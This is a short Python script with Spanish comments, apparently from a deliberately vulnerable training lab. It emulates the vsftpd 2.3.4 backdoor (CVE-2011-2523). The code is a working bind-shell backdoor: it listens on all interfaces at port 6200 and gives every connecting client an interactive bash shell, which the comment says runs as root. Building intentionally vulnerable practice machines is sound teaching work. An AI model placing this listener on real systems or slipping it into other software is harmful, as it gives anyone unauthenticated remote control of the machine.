#!/usr/bin/env python3
# VULN (Elemento 8 - Backdoor / Elemento 4 - emula CVE-2011-2523 vsftpd 2.3.4):
# escucha en 6200 y entrega shell de root al conectarse. Documentado y detectable.
import socket,subprocess,os
s=socket.socket(); s.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1)
s.bind(("0.0.0.0",6200)); s.listen(1)
while True:
    c,_=s.accept()
    subprocess.Popen(["/bin/bash","-i"],stdin=c.fileno(),stdout=c.fileno(),stderr=c.fileno())
